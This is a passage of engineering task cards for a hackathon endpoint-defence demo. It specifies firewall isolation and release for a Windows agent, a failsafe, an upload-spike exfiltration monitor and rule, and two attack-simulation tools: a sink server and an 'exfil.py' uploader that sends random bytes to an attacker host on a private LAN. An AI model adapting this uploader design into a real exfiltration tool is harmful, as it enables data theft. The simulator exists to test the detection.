Firewall commands fail with access denied -> not elevated (`([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)` must print `True`) or policy-managed: use another laptop as DESK-01.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "isolate: save, allow SOC, block, verify, rollback", "check the order test (a) and the already-isolated guard (b)".

---

## C1.6 · `release` command
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** C3 · **Hardware:** partly (HUMAN on DESK-01)
**Depends on:** C1.5, C1.4 · **Blocks:** C1.7, C1.12
**Covers (old IDs):** C1.6 (role C §C-1.1 "Release")
**Read first:** role C §C-1.1; contract §12.1 (`POST /api/control/release`)

### Goal
`release` undoes isolation exactly (restores the saved firewall state, removes the `BVL` rule group) and optionally resumes the processes the agent suspended.

### Files
- Create: `agent/tests/test_release.py`
- Modify: `agent/isolation.py` (add `release`), `agent/desk_agent.py` (only `build_agent`: register `release`)
- Do NOT touch: `agent/release.ps1` (C1.7)

### Interface (exact)
```python
# agent/isolation.py (added)
    def release(self, args: dict) -> tuple[bool, str]
```
Command args: `{"resume_suspended": bool}` (optional, default `false`; new name) — when true, also call `procctl.resume_pid` for every pid in `procctl.SUSPENDED`.
Steps:
1. Read `state.json`. If no `firewall_profiles`/`isolated_at` (not isolated): `(True, "not isolated (nothing to release)")` (still handles `resume_suspended`).
2. Build ONE PS script from the saved values (re-validate each value against the whitelists from C1.5: names in `PROFILES`, `Enabled` in `{"True","False"}`, action in `{"Allow","Block","NotConfigured"}`; an invalid entry is replaced by `-Enabled True -DefaultOutboundAction Allow` for that profile and mentioned in the detail):
   ```
   $ErrorActionPreference='Continue'
   Set-NetFirewallProfile -Profile Domain -Enabled True -DefaultOutboundAction NotConfigured
   Set-NetFirewallProfile -Profile Private -Enabled True -DefaultOutboundAction Allow
   Set-NetFirewallProfile -Profile Public -Enabled True -DefaultOutboundAction Allow
   Remove-NetFirewallRule -Group 'BVL' -ErrorAction SilentlyContinue
   ```
   (values from the saved state; the allow rule is removed LAST).
3. Verify with PS call 2: `Get-NetFirewallProfile -Profile Domain,Private,Public | Select-Object Name,@{n='DefaultOutboundAction';e={[string]$_.DefaultOutboundAction}} | ConvertTo-Json -Compress` equals the saved actions, and `(Get-NetFirewallRule -Group 'BVL' -ErrorAction SilentlyContinue | Measure-Object).Count` prints `0`. Mismatch -> `(False, "release incomplete: <what differs>; run agent\\release.ps1")` and keep `state.json`.
4. On success remove `firewall_profiles` and `isolated_at` from `state.json` (keep other keys), return `(True, "released: Domain=<a> Private=<b> Public=<c>, BVL rules removed" + (", resumed pids [..]" if any))`.
`release` must be idempotent and must work after an agent restart (it only depends on `state.json`). Register: `agent.register_command("release", iso.release)`.

### Steps
1. Implement `release` and the resume handling.
2. Tests with the fake runner: (a) after `isolate` then `release`: scripts contain `Set-NetFirewallProfile -Profile Domain -Enabled True -DefaultOutboundAction NotConfigured` (values equal to what the fake state returned), and `Remove-NetFirewallRule -Group 'BVL'` appears AFTER the last `Set-NetFirewallProfile`; `state.json` no longer has `firewall_profiles`/`isolated_at` but keeps `usbstor_start_prev` if present; detail starts `released:`; (b) release when not isolated -> `(True, "not isolated (nothing to release)")`, runner not called; (c) verification mismatch (fake runner reports `Block`) -> `ok False`, state kept; (d) `resume_suspended: true` resumes a spawned stopped child process and the detail lists its pid; false/absent leaves it stopped; (e) a tampered state value that is not one of the whitelisted actions is replaced by `Allow`, and the script contains none of the tampered text; (f) `release` twice -> second returns not-isolated; (g) via fake backend: `send_cmd("DESK-01","release",{})` -> `cmd_result`; `"release" in capabilities`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_release.py -q` → all pass (a-g).
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Fake runner (as in C1.5). Real check in C1.12.

### HUMAN steps (if any)
In C1.12.

### Out of scope
Failsafe timer, `release.ps1` (C1.7). Dashboard Release button (B2.x).

### Gotchas
- Restore exactly what was saved (`NotConfigured` stays `NotConfigured`); do not "fix" it to `Allow`.
- Remove the allow rule LAST.
- Never delete `state.json` entirely: D's USB block value lives there.

### If blocked
If a verification keeps failing on a locked-down laptop, run `agent\release.ps1` (C1.7) and report the policy that interferes.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "release restores saved state", "check order + idempotence tests".

---

## C1.7 · Failsafe auto-release + `agent/release.ps1`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** C3 · **Hardware:** partly (HUMAN on DESK-01)
**Depends on:** C1.6 · **Blocks:** C1.12, D3.4 (D's `usb_monitor_release.ps1` is invoked by this script)
**Covers (old IDs):** C1.7 (+ R2)
**Read first:** contract §17; role C C1.7; R2

### Goal
Isolation can never strand a laptop: the agent auto-releases after `isolation_failsafe_min` minutes and reports it as `response.release` with `by: "failsafe"` (contract §11.2, §17), and `agent\release.ps1` restores the firewall from `state.json` even if the agent is dead, then runs every `agent\modules\*_release.ps1` (R2).

### Files
- Create: `agent/release.ps1`, `agent/tests/test_failsafe.py`
- Modify: `agent/isolation.py` (add `failsafe_tick`), `agent/desk_agent.py` (only `build_agent`: add a 1 s ticker)
- Do NOT touch: `agent/modules/usb_monitor_release.ps1` (D owns it)

### Interface (exact)
```python
# agent/isolation.py (added)
    def failsafe_tick(self, failsafe_min: float, emit) -> None
        # if is_isolated() and clock() - isolated_at >= failsafe_min * 60:
        #   log WARNING "FAILSAFE: isolation older than <n> min, releasing"; ok, detail = self.release({"resume_suspended": True})
        #   emit({"type": "response.release", "severity": "info" if ok else "medium", "layer": "response",
        #         "title": f"Failsafe released {host} after {n} min",
        #         "data": {"host": host, "ok": ok, "detail": detail, "cmd_id": None, "by": "failsafe", "csf": ["RC.RP"]}})
```
`build_agent`: `agent.add_ticker("failsafe", lambda: iso.failsafe_tick(cfg["isolation_failsafe_min"], agent.emit), 1.0)`. The timer is based on `isolated_at` in `state.json`, so it also fires after an agent restart. The event goes over `/ws/agent` like any agent event; B's hub sees `by: "failsafe"` and clears the dashboard's `isolated` flag (B1.6). `release.ps1` (agent dead) emits nothing: the operator clicks Release afterwards to resync the dashboard.

`agent/release.ps1` behaviour (run: `powershell -ExecutionPolicy Bypass -File agent\release.ps1` from an elevated PowerShell; no parameters):
1. Admin check: `([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)`; if false print `ERROR: run this in an elevated PowerShell (Run as administrator)` and `exit 1`.
2. `$state = Join-Path $PSScriptRoot 'state.json'`. If it exists and has `firewall_profiles`: for each entry, validate `Name` in Domain/Private/Public, `Enabled` in True/False, `DefaultOutboundAction` in Allow/Block/NotConfigured (skip invalid ones with a warning), run `Set-NetFirewallProfile -Profile <Name> -Enabled <Enabled> -DefaultOutboundAction <Action>`, print `restored <Name>: Enabled=<..> DefaultOutboundAction=<..>`. If the file is missing/has no profiles: apply Windows defaults to all three (`-Enabled True -DefaultOutboundAction Allow`) and print `no saved state: applied defaults (Allow)`.
3. `Remove-NetFirewallRule -Group 'BVL' -ErrorAction SilentlyContinue`; print `removed BVL firewall rules`.
4. Remove only the keys `firewall_profiles` and `isolated_at` from `state.json` (keep the rest, e.g. `usbstor_start_prev`); write back with `[System.IO.File]::WriteAllText($state, $json, (New-Object System.Text.UTF8Encoding $false))` (**no BOM**).
5. For each `Get-ChildItem -Path (Join-Path $PSScriptRoot 'modules') -Filter '*_release.ps1' -ErrorAction SilentlyContinue | Sort-Object Name`: print `running <name>`; `try { & $_.FullName } catch { Write-Warning "<name> failed: $($_.Exception.Message)" }` (a failing module script never stops the others).
6. Print `Get-NetFirewallProfile | Select Name,Enabled,DefaultOutboundAction | Format-Table -AutoSize` and `exit 0`.
Expected output (normal case): lines `restored Domain: ...` x3, `removed BVL firewall rules`, optional `running usb_monitor_release.ps1`, then the table with `Allow`/`NotConfigured` (never `Block`).

### Steps
1. Implement `failsafe_tick` and register the ticker.
2. Write `release.ps1` per the behaviour above (ASCII only, no BOM issues, `$ErrorActionPreference = 'Continue'`).
3. Tests (Linux): `failsafe_tick` with fake clock/runner: isolated 9 min ago with `failsafe_min=10` -> no release; 10.1 min -> `release` called once (runner saw the Set-NetFirewallProfile script) and the fake `emit` got exactly one `response.release` with `data.by == "failsafe"`, `data.cmd_id is None`, `data.csf == ["RC.RP"]`; not isolated -> nothing; after an `Isolation` object is recreated from the same `state.json` the failsafe still fires (restart case). Static test of `release.ps1`: file exists, contains `Remove-NetFirewallRule -Group 'BVL'`, `*_release.ps1`, `state.json`, `firewall_profiles`, `UTF8Encoding $false`, `IsInRole`, and contains no non-ASCII bytes.
4. Do NOT run `release.ps1` for real in pytest (it changes the firewall); the Windows verification is the HUMAN step below.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_failsafe.py -q` → all pass (failsafe tests + static `release.ps1` checks).
- [ ] `pytest` (whole repo) passes.
- [ ] HUMAN steps below done twice ("Tested twice", role C).

### How to test without hardware
Fake clock + fake runner; static checks on the script text.

### HUMAN steps (if any)
On DESK-01 (elevated PowerShell), twice:
1. Start the agent with `isolation_failsafe_min: 1` in a local yaml copy (`agent\agent.local.yaml`).
2. Send `isolate` (fake backend: `curl.exe -s -X POST http://<backend>:8000/fake/cmd -H "Content-Type: application/json" -d "{\"host\":\"DESK-01\",\"cmd\":\"isolate\"}"`). Check: `Get-NetFirewallProfile | Select Name,DefaultOutboundAction` shows `Block`.
3. Wait ~65 s. Expected agent log `FAILSAFE: isolation older than 1 min, releasing`, the same command now shows `Allow`/`NotConfigured`, and the timeline shows `response.release` with `by: failsafe`.
4. Repeat, but this time kill the agent (`Ctrl+C`) after isolating, then run `powershell -ExecutionPolicy Bypass -File agent\release.ps1`. Expected output as described above; internet works again (`Test-NetConnection 1.1.1.1 -Port 443 -InformationLevel Quiet` -> `True`).
5. Confirm `agent\state.json` has no BOM: `Format-Hex agent\state.json -Count 3` must not start with `EF BB BF`.

### Out of scope
D's `usb_monitor_release.ps1`. B's hub handling of the failsafe event (B1.6).

### Gotchas
- Windows PowerShell 5.1 `Set-Content -Encoding UTF8` writes a BOM; Python tolerates it (C1.5 reads `utf-8-sig`) but D's script may not: write without BOM as specified.
- `release.ps1` must work with the agent dead and must not require Python.
- Never block on a module script: wrap in try/catch.

### If blocked
`Set-NetFirewallProfile` access denied -> not elevated.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "failsafe + response.release by=failsafe + release.ps1 (R2)", "paste HUMAN step 3 and 4 output".

---

## C1.8 · Exfiltration monitor + `config/allowlist.yaml`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** L · **Milestone:** C3 · **Hardware:** partly (HUMAN in C1.12)
**Depends on:** C1.1 · **Blocks:** C3.2 (rule input), C3.5
**Covers (old IDs):** C1.8 (role C §C-1.2)
**Read first:** contract §11.2 (`net.upload_spike`); role C §C-1.2

### Goal
Detect "large upload to a destination we do not trust", name the process, and emit `net.upload_spike`. Allowlisted destinations (e.g. a backup to the SOC) produce no alarm.

### Files
- Create: `agent/exfil_monitor.py`, `agent/allowlist.py`, `config/allowlist.yaml`, `agent/tests/test_exfil_monitor.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: add a ticker)
- Do NOT touch: `backend/bvl/rules/exfil.py` (C3.2)

### Interface (exact)
`config/allowlist.yaml` (create exactly):
```yaml
upload_allowlist:
  - {name: "SOC / backup server", cidr: "192.168.43.10/32"}
  - {name: "Microsoft update", domains: ["*.windowsupdate.com", "*.microsoft.com"]}   # resolved at agent start
```
```python
# agent/allowlist.py
class Allowlist:
    def __init__(self, entries: list[dict], resolver=socket.getaddrinfo) -> None
        # cidr entries -> ipaddress.ip_network(cidr, strict=False)
        # domain entries: strip a leading "*." and resolve the base domain (A/AAAA) ONCE at construction; resolved addresses are added as /32 (/128) networks; resolution errors are logged and ignored (wildcards cannot be resolved exactly: documented limitation)
    def is_allowed(self, ip: str) -> bool
    @classmethod
    def from_file(cls, path: str | Path | None = None) -> "Allowlist"     # default <repo>/config/allowlist.yaml; missing file -> empty list + WARNING
# agent/exfil_monitor.py
@dataclass
class ProcSample: pid: int; name: str; exe: str; io_bytes: int      # io_bytes = io_counters().write_bytes + other_bytes (Windows counts network in other_bytes/write_bytes)
@dataclass
class Conn: pid: int; remote_ip: str; remote_port: int
class PsutilSources:
    def bytes_sent(self) -> int                    # psutil.net_io_counters().bytes_sent
    def processes(self) -> dict[int, ProcSample]   # psutil.process_iter(["pid","name","exe"]) + p.io_counters(); skip processes raising AccessDenied/NoSuchProcess/ZeroDivision; on platforms where io_counters lacks other_bytes (Linux) use write_bytes only
    def connections(self) -> list[Conn]            # psutil.net_connections(kind="tcp") with status == "ESTABLISHED" and raddr set and pid not None
class ExfilMonitor:
    def __init__(self, host: str, cfg: dict, allowlist: Allowlist, emit, sources=None, clock=time.time) -> None
        # cfg = agent.yaml "exfil": {min_rate_bps: 2000000, sustain_s: 3, sample_s: 1.0}
    def sample(self) -> None        # call every cfg["sample_s"] seconds
```
`sample()` algorithm (exact):
1. `now`, `sent = sources.bytes_sent()`, `procs = sources.processes()`. First call: store baselines, return. Else `dt = now - last_now`; `host_rate = (sent - last_sent) / dt` (clamp negative to 0); per-process `proc_rate[pid] = max(0, io_bytes - last_io[pid]) / dt` (pids unseen before: 0).
2. If `host_rate > min_rate_bps`: if `above_since is None`: `above_since = now; sent_at_start = last_sent`. Else (`host_rate <= min_rate_bps`): `above_since = None`; return (after updating baselines).
3. If `now - above_since < sustain_s`: return (not sustained yet).
4. Candidates = `Conn`s from `sources.connections()` whose `remote_ip` is NOT allowlisted. If none: return (everything allowlisted or no connection: **emit nothing**; log INFO "upload above threshold but destination allowlisted").
5. Pick the candidate whose pid has the highest `proc_rate` (ties, or all zero because per-process counters do not show network on this machine: lowest pid; this is the "attribute by connection only" fallback). Throttle: if `now - last_emit[pid] < 10`: return. Else emit:
   `{"type":"net.upload_spike","severity":"medium","title":"Upload spike from <process> to <ip>:<port>"[:80],"data":{"pid":pid,"process":name,"exe":exe,"remote_ip":ip,"remote_port":port,"rate_bps":int(proc_rate or host_rate),"bytes_total":sent - sent_at_start,"allowlisted":False}}`.
6. Update baselines at the end of every call. `build_agent`: `mon = ExfilMonitor(cfg["host"], cfg["exfil"], Allowlist.from_file(), agent.emit); agent.add_ticker("exfil", mon.sample, cfg["exfil"]["sample_s"])`.
(`rate_bps` = bytes per second despite the name, as in the config key `min_rate_bps: 2000000` = 2 MB/s.)

### Steps
1. Implement the three files and the yaml.
2. Tests with `FakeSources` (settable `sent`, `procs`, `conns`) and a manual clock (call `sample()` once per simulated second): (a) 5 s of 100 KB/s -> no event; (b) 4 s of 5 MB/s with a non-allowlisted connection -> exactly one `net.upload_spike` at the 4th sustained sample (sustain 3 s), `data.pid`, `process`, `exe`, `remote_ip`, `remote_port`, `allowlisted false`, `bytes_total` ~ bytes since the rate first exceeded the threshold (assert within 1 sample's worth), `rate_bps >= 2_000_000`; (c) rate above threshold for only 2 s then drop -> nothing, and a later burst restarts the timer; (d) same traffic but the only connection goes to `192.168.43.10` (allowlisted) -> nothing emitted; (e) two processes, higher `proc_rate` wins; (f) all `proc_rate` zero -> lowest pid with a non-allowlisted connection wins; (g) continuing spike: second event not before 10 s for the same pid, then emitted again; (h) a new pid during the spike is emitted immediately; (i) `Allowlist`: `192.168.43.10` allowed, `192.168.43.11` not; a wildcard domain with a fake resolver returning a specific address allows that address; resolver raising is tolerated; `from_file` on the real yaml loads 2 entries; (j) `PsutilSources().bytes_sent()` returns an int on Linux, `connections()` returns a list without raising.
3. Windows-only test (`skipif`): `PsutilSources().processes()` contains the current pid with `io_bytes >= 0`.
4. Add `upload_allowlist` explanation to `agent/README.md`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_exfil_monitor.py -q` → all pass (a-j).
- [ ] `pytest` (whole repo) passes.
- [ ] Real-machine check (C1.12): detects `tools/attack/exfil.py` within 5 s.

### How to test without hardware
`FakeSources` + manual clock.

### HUMAN steps (if any)
In C1.12 (needs `exfil.py` and the sink). Specifically verify on DESK-01 that `psutil.Process(pid).io_counters()` of the uploading process rises (`other_bytes` or `write_bytes`) while uploading; if not, the connection-only fallback (step 5) is what runs.

### Out of scope
Classification and response (rule C3.2). Npcap/scapy per-destination counts (stretch, not planned).

### Gotchas
- Scanning all processes each second must stay under ~100 ms; skip processes quickly on errors.
- `psutil.net_connections` needs elevation on some systems for other users' processes: the agent is elevated.
- Event `severity` is `medium`: the alert severity comes from the rule.
- Do not resolve DNS in `sample()`; only at construction.

### If blocked
Per-process counters do not include network bytes -> fallback in step 5 (attribution by connection only), as written in the role file.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "exfil monitor + allowlist", "check allowlisted = silent (test d) and fallback (test f)".

---

## C3.2 · `ExfilRule`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** C3 · **Hardware:** no
**Depends on:** C3.4, B1.5 (fallback in `c_common.py`); needs D's `BadgeLedger` only through `st.extras` (R5) · **Blocks:** C3.5
**Covers (old IDs):** C3.2
**Read first:** contract §11.2, §13, §24.2; role C C3.2; R5

### Goal
Turn a `net.upload_spike` into a classified critical/high alert with containment: suspend the process, isolate the host.

### Files
- Create: `backend/bvl/rules/exfil.py`
- Modify: `backend/tests/test_rules_c.py` (append section `# --- ExfilRule ---`), `backend/bvl/rules/__init__.py` (add **only** the line `("exfil", "ExfilRule"),` to the rule table; B resolves conflicts), `config/rules.yaml` (only the `exfil:` block)
- Do NOT touch: other rules

### Interface (exact)
```python
class ExfilRule(Rule):
    name = "exfil"
    subscribes = ("net.upload_spike",)
    def __init__(self, bindings: Bindings | None = None) -> None
    def on_event(self, ev, st, ctx) -> None
```
Config block (`config/rules.yaml`): `exfil: {min_rate_bps: 2000000, sustain_s: 3, cooldown_s: 60}` (the first two are read by the agent's yaml too; the rule only uses `cooldown_s`, default 60).
Logic of `on_event`:
1. `d = ev["data"]`; if `d.get("allowlisted")` is true: return.
2. `host = ev["host"]`; `zone = bindings.zone_for_host(host)`; `body = bool(zone) and st.body_in(zone)`.
3. `ledger = st.extras.get("badge_ledger")`; `unbadged = bool(ledger and ledger.has_unbadged_inside())` (R5; missing ledger = False).
4. Classification: `not body` -> `"remote_malware"`, severity `critical`; `body and unbadged` -> `"physical_intruder"`, `critical`; `body and not unbadged` -> `"insider"`, `high`.
5. `if not ctx.cooldown(f"exfil:{host}", cfg.get("cooldown_s", 60))`: return (no alert, no commands).
6. Commands (all three classes: decision documented, "suspend anyway, it is data loss"): `ctx.command(host, "suspend", {"pid": d["pid"]}, reason="exfiltration")` then `ctx.command(host, "isolate", None, reason="exfiltration")`.
7. `ctx.alert("alert.exfiltration", severity=<above>, title=f"Exfiltration from {host}: {d['process']}" (<=80 chars), explanation=<below>, response="process suspended, host isolated", csf=["PR.DS-02","DE.CM-01","DE.CM-09","DE.AE-03","DE.AE-08"], zone=zone, host=host, data={"classification":..., "pid":..., "process":..., "remote_ip":..., "remote_port":..., "bytes_total":..., "rate_bps":...}, related=[ev["id"]])`.
Explanation templates (`<mb>` = `pretty_bytes(bytes_total)`, `<dest>` = `remote_ip:remote_port`):
- remote_malware: `"A program (<process>, pid <pid>) on <host> uploaded <mb> to <dest>, which is not on the allowlist, while nobody was at the desk. Classified as remote attacker or malware: process suspended, <host> isolated."`
- insider: `"A program (<process>, pid <pid>) on <host> uploaded <mb> to <dest>, which is not on the allowlist, while a badged person was at the desk. Classified as insider or user action: process suspended, <host> isolated."`
- physical_intruder: `"A program (<process>, pid <pid>) on <host> uploaded <mb> to <dest>, which is not on the allowlist, while someone without a valid badge was at the desk. Classified as physical intruder: process suspended, <host> isolated. Security: go to the room now."`

### Steps
1. Implement the rule and register it.
2. Tests (`test_exfil_*`), spike event data `{pid:4242, process:"python.exe", exe:"C:\\Python\\python.exe", remote_ip:"192.168.43.23", remote_port:9000, rate_bps:8000000, bytes_total:52428800, allowlisted:False}`, host DESK-01 bound to `desk`: (1) desk empty -> one alert, severity `critical`, `data.classification == "remote_malware"`, `ctx.commands == [("DESK-01","suspend",{"pid":4242}),("DESK-01","isolate",None)]`, explanation equals the remote template with `52.4 MB` and `192.168.43.23:9000`; (2) `allowlisted: True` -> nothing; (3) body in desk, ledger (a tiny test class with `has_unbadged_inside()` False) in `st.extras["badge_ledger"]` -> `high`, `insider`, both commands; (4) body + ledger True -> `critical`, `physical_intruder`, explanation ends "go to the room now."; (5) body, no ledger in extras -> `insider`; (6) second spike at +30 s from a different pid -> no new alert/commands; at +61 s -> a new alert; (7) `data.csf == ["PR.DS-02","DE.CM-01","DE.CM-09","DE.AE-03","DE.AE-08"]`, `related == [spike id]`; (8) host without zone binding -> `remote_malware`; (9) title length <= 80 for a 40-char process name.

### Acceptance criteria (all must pass)
- [ ] `pytest backend/tests/test_rules_c.py -q -k exfil` → all pass.
- [ ] `python -c "import sys; sys.path.insert(0,'backend'); from bvl.rules.exfil import ExfilRule"` exits 0.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
`FakeState(occupied=...)`, `FakeCtx`; integration in C3.5.

### HUMAN steps (if any)
none

### Out of scope
The agent's detection (C1.8). Release (operator button; B).

### Gotchas
- `suspend` is sent before `isolate` so the stalled upload does not hold a connection open through the firewall change.
- Per-host cooldown means a second malicious process within 60 s is not auto-handled: say so if asked.
- Presence unavailable (blinded/uncalibrated) is not special-cased here (gap, see report); `st.body_in` decides.

### If blocked
D's `BadgeLedger` missing -> `st.extras.get("badge_ledger")` is None -> treated as no unbadged person (R5); tests use their own tiny class.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "ExfilRule 3 classes", "check suspend-then-isolate order and cooldown".

---

## C4.3 · `sink_server.py`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** S · **Milestone:** C3 · **Hardware:** no
**Depends on:** C4.1 · **Blocks:** C4.4
**Covers (old IDs):** C4.3 (new ID: `sink_server.py` row of role C C-4)
**Read first:** contract §6.3 (port 9000); role C C-4

### Goal
The attacker's receiving end: an HTTP server on port 9000 that accepts uploads, throws the bytes away, and prints the rate.

### Files
- Create: `tools/attack/sink_server.py`, `tools/tests/test_sink_server.py`
- Modify: none
- Do NOT touch: other `tools/` files

### Interface (exact)
CLI: `py tools\attack\sink_server.py --port 9000 [--host 0.0.0.0]` (defaults: port 9000, host 0.0.0.0).
- `POST /upload` with `Content-Length: N`: read the body in 64 KiB chunks, discard, count. (The client always sends `Content-Length`; chunked encoding is not supported -> reply 411.) Reply `200` JSON `{"received": <bytes>}` at the end.
- `GET /health` -> 200 `ok`.
- Client address must be private (`ipaddress.ip_address(addr).is_private`) else 403 (guardrail).
- Console (stdout), from the moment the first byte arrives, every 1.0 s: `[sink] <total_mb:.1f> MB received, <rate_mb_s:.1f> MB/s (from <client_ip>)`; at the end of an upload: `[sink] upload finished: <mb:.1f> MB in <secs:.1f> s (avg <avg:.1f> MB/s)`; a broken connection: `[sink] upload aborted after <mb:.1f> MB`. Startup line: `[sink] listening on <host>:<port> (discarding all uploads)`. MB = 1_000_000 bytes.
Implementation: `http.server.ThreadingHTTPServer` + `BaseHTTPRequestHandler`; `class SinkServer` with `start()/stop()` and attributes `total_bytes`, `uploads` (list of dicts) so tests can run it in-process; `main(argv=None)`.

### Steps
1. Implement; the per-second printer is a daemon thread started with the server.
2. Tests: start `SinkServer(host="127.0.0.1", port=0)`; POST a 3,000,000-byte random body with the right `Content-Length` -> 200 and `{"received": 3000000}`; `server.total_bytes == 3_000_000`; `GET /health` 200; a request without Content-Length -> 411. Capture stdout: contains `[sink] listening on`, and after an upload `[sink] upload finished: 3.0 MB`.

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_sink_server.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Loopback in-process.

### HUMAN steps (if any)
On the ATTACKER laptop: `py tools\attack\sink_server.py --port 9000` and make sure the Windows firewall lets 9000 in: `New-NetFirewallRule -DisplayName "BVL sink" -Direction Inbound -Protocol TCP -LocalPort 9000 -Action Allow -Profile Any` (remove after the hackathon: `Remove-NetFirewallRule -DisplayName "BVL sink"`).

### Out of scope
The uploader (C4.4). Storing any received data.

### Gotchas
- Never write received bytes to disk.
- Print from a single thread (the ticker) to avoid interleaved lines.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "sink server", "check discard + private-client guard".

---

## C4.4 · `exfil.py` (the "malware")
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** S · **Milestone:** C3 · **Hardware:** no (real run in C1.12/C3.5)
**Depends on:** C4.1, C4.3 · **Blocks:** C1.12, C3.5
**Covers (old IDs):** C4.4 (new ID: `exfil.py` row of role C C-4)
**Read first:** contract §18.9-10; role C C-4

### Goal
Script that plays malware on DESK-01: uploads random in-memory bytes to the attacker's sink (never real files).

### Files
- Create: `tools/attack/exfil.py`, `tools/tests/test_exfil_script.py`
- Modify: none
- Do NOT touch: other `tools/` files

### Interface (exact)
CLI: `py tools\attack\exfil.py --to http://<attacker>:9000/upload --mb 500 [--chunk-kb 256]` (`--to` required; `--mb` default 500; `--chunk-kb` default 256).
Behaviour: `ip = _safety.check_url(to)`; `_safety.announce(f"upload {mb} MB of random bytes to {to}", ip)`; print `[exfil] pid=<os.getpid()>`; POST to `to` with header `Content-Length: <total>` and `Content-Type: application/octet-stream`, body a generator that yields `os.urandom(chunk)` pieces until `total = mb * 1_000_000` bytes were produced (last chunk shortened) and prints, once per second from a counter updated by the generator: `[exfil] sent <sent_mb:.1f> MB / <mb> MB (<rate:.1f> MB/s)`. Ends with `[exfil] done: <mb:.1f> MB in <secs:.1f> s`, exit 0. Connection error: `[exfil] connection error after <sent_mb:.1f> MB: <message>`, exit 1. Refused target: exit 2 via `_safety`. No file is ever opened for reading.
Expected console, demo:
```
[attack-sim] about to: upload 500 MB of random bytes to http://192.168.43.23:9000/upload -> 192.168.43.23 (private LAN only)
[exfil] pid=4812
[exfil] sent 9.1 MB / 500 MB (9.1 MB/s)
...
```

### Steps
1. Implement.
2. Tests: start `SinkServer` (C4.3) on loopback; run with `--to <that sink>/upload --mb 2` -> exit 0, `sink.total_bytes == 2_000_000`, output contains `[exfil] done:`; a public-IP target -> exit 2, nothing sent; a closed-port target -> exit 1; assert the script source has no `open(` call (static: `"open(" not in source`).

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_exfil_script.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Loopback with the in-process sink.

### HUMAN steps (if any)
Real run in C1.12 / C3.5: sink on ATTACKER, `exfil.py` on DESK-01.

### Out of scope
Detection (C1.8). Throttling options (not needed).

### Gotchas
- `Content-Length` must be set explicitly so the sink (and the HTTP client) do not use chunked encoding.
- The process name will be `python.exe`: normal for the demo ("pretend malware").
- `--mb 500` at hotspot speeds may take > 60 s; the demo stops it by suspension.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "exfil.py uploader", "check the private-IP refusal test".

---

## C1.12 · HUMAN: DESK-01 verification pass (lock, isolate/release, exfil)
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** C3 · **Hardware:** yes (DESK-01, ATTACKER, SOC)
**Depends on:** C1.7, C1.8, C4.4, C1.2, C1.3 · **Blocks:** C3.5
**Covers (old IDs):** C1.12 (new ID: role C "Test early whether established TCP connections keep flowing", C1.8 "verify on the laptop", "rehearsed 3× on DESK-01")
**Read first:** role C §C-1.1, §C-1.2, "When you are blocked"; contract §21 risk 3

### Goal
Everything Windows-specific is verified on the real machine and the results are written down: isolation order, established connections, per-process counters, exfil detection time, release, failsafe.

### Files
- Create: none
- Modify: none (put results in the PR/issue comment; if a fix is needed, open a PR against the owning card)
- Do NOT touch: code (this is a verification card)

### Interface (exact)
Run every command in an **elevated PowerShell** on DESK-01 in the logged-in user's session. Replace `<soc>` / `<attacker>` with the IPs from `config/hosts.yaml`. The agent runs with the real backend, or with `agent/tests/fake_backend.py` (`/fake/cmd` to send commands).

### Steps
1. **Elevation check:** `([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)` -> expected `True`.
2. **Firewall baseline:** `Get-NetFirewallProfile | Select Name,Enabled,DefaultOutboundAction`. Write the three rows down.
3. **Isolate:** send `isolate`. Expected `cmd_result.detail` like `isolated: SOC reachable=True, internet reachable=False (probe 1.1.1.1:443)` within 5 s. Then:
   - `Get-NetFirewallProfile | Select Name,DefaultOutboundAction` -> all `Block`.
   - `Get-NetFirewallRule -Group BVL | Select DisplayName,Direction,Action` -> `BVL-allow-soc  Outbound  Allow`.
